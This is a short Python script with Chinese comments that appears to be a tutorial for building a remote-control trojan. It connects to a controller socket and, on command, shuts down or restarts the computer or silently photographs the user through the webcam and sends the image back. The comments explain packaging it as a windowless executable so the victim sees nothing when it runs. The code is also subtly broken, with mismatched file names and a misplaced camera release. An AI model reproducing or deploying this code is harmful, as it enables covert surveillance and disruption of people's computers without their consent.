from socket import*  #导入网络编程模块
import os  #导入电脑操作系统
import cv2#导入视觉图像处理
s = socket()
s.connect(('127.0.0.1',8087))  #本机测试


choice = s.recv(1024).decode() #接收选择，并解码
if choice == '1':
    os.system('shutdown -s -t 60')  #系统指令，-s关机
elif choice == '2':
    os.system('shutdown -r -t 60')  #-r重启

# s#htdown -a可取消命令

elif choice == '3':
    #先确保安装opencv-python，一个计算机图像视觉处理库
    #pip3 install opencv-python不稳定，使用pip install opencv-python -i https://pypi.tuna.tsinghua.edu.cn/simple
    #返回值=工具.功能（参数）

    cap=cv2.VideoCapture(0)#0是默认摄像头，打开摄像头

    ret,frame = cap.read()#若ret为true，有frame，为false，frame为空
    #读取一帧图像
    ret,frame = cap.read()#确保摄像头开启时间
    cv2.imwrite('1.png',frame)#写入功能，把图像保存到电脑

cap.release()#关闭摄像头

#接下来发送文件到后台
file_size=os.path.getsize('i.png') #计算文件大小
s.send(str(file_size).encode())#数字转字符串，再编二进制，发送到后台
#总结：
#s.send(字符串.encode()) 字符转二进制
#s.send(str（数字）.encode()) 数字转字符再转二进制
#s.send(二进制数据）
s.recv(1024).decode()#等待确认
with open('1.png','rb')as file:#rb只读，
    for data in file:#一点点获取内容
        s.send(data)#图片本身就是二进制数据
      #确保下载 pip3 install pyinstaller
        #在文件路径输入cmd：D:\Users\Ting\PycharmProjects\pythonProject>pyinstaller -F -w -i 1 木马.py
        #pyinstaller：调用的打包工具。

#-F (大写)：代表 Onefile。意思是把所有的依赖库、代码、环境全部打包成单独的一个 .exe 文件。方便发送给别人。

#-w (小写)：代表 Windowed。意思是运行这个程序时不显示黑色的命令行窗口（CMD 黑框）。这非常适合做后台静默运行的木马，受害者双击后什么都不会弹出来。

#-i 1：代表 Icon。意思是为生成的 exe 设置一个图标。

#木马.py：你要打包的 Python 源代码文件。

